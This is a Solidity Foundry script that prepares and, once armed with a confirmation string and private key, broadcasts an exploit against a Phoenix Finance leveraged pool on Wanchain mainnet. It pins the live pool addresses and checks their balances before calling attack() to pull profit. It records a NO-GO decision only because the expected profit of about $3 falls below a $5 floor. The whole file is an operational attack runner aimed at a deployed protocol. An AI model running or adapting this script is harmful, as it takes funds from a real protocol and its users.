// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../src/PhoenixWanExploit.sol";

interface VmScript255 {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

/// @notice EX-255 Phoenix Finance Wanchain guarded broadcast script.
/// NO-GO verdict: in-chain net ~$3.05, all-in ETH-treasury net ~$2.21 < $5 GO floor,
/// and WanBridge retires as early as 2026-12-31. Dry-run by default; broadcast only with
/// CONFIRM_BROADCAST=YES_EX255_NO_GO and PRIVATE_KEY from env. Never prints keys.
contract PhoenixWanExecute {
    VmScript255 constant vm = VmScript255(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant POOL = 0xF6A75197613193bc338A18B28dA3B2cC6dfFAC9A;
    address constant USDT = 0x11e77E27Af5539872efEd10abaA0b408cfd9fBBD;
    address constant XRP_STAKE = 0xb9B07131c806435F72250A4Ed6FB2DCE912b9Ec4;
    bytes32 constant CONFIRM_HASH = keccak256("YES_EX255_NO_GO");

    function _log(string memory s) internal view {
        (bool ok,) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }

    function run() external {
        require(block.chainid == 888, "ABORT: wrong chain id (want Wanchain 888)");
        require(POOL.code.length == 3111, "ABORT: leveragedPool proxy code size changed");
        require(IStakePoolX(XRP_STAKE).poolBalance() == 4_000_000, "ABORT: XRP stakePool balance changed from 4,000,000 raw");
        require(IERC20X(USDT).balanceOf(POOL) == 3, "ABORT: pool residual USDT changed from 3 raw");

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        bool armed = keccak256(bytes(confirm)) == CONFIRM_HASH && pk != 0;
        if (!armed) {
            _log("DRY_RUN preflight OK: Wanchain 888, USDT-XRP pool, XRP stakePool=4,000,000 raw, pool USDT=3 raw.");
            _log("VERDICT NO-GO: fork net 3.051861 USDT / all-in ~$2.21 < $5 floor; WanBridge retires 2026-12-31.");
            _log("Broadcast requires CONFIRM_BROADCAST=YES_EX255_NO_GO and PRIVATE_KEY env; no tx sent.");
            return;
        }

        address sender = vm.addr(pk);
        uint256 minProfit = vm.envOr("MIN_PROFIT_RAW", uint256(2_900_000));
        PhoenixWanExploit exploit = new PhoenixWanExploit();
        (uint256 amountUsdt, uint256 totalPulled) = exploit.quoteRequired();
        require(IERC20X(USDT).balanceOf(sender) >= totalPulled, "ABORT: sender USDT below required attack capital");
        require(amountUsdt > 0, "ABORT: zero amount");

        vm.startBroadcast(pk);
        IERC20X(USDT).approve(address(exploit), type(uint256).max);
        uint256 profit = exploit.attack(minProfit);
        vm.stopBroadcast();
        _log("Broadcast complete: full path executed; USDT returned to sender.");
        _log(minProfit == 0 ? "profit checked in tx; see explorer" : "profit >= minProfitRaw checked on-chain");
        profit;
    }
}
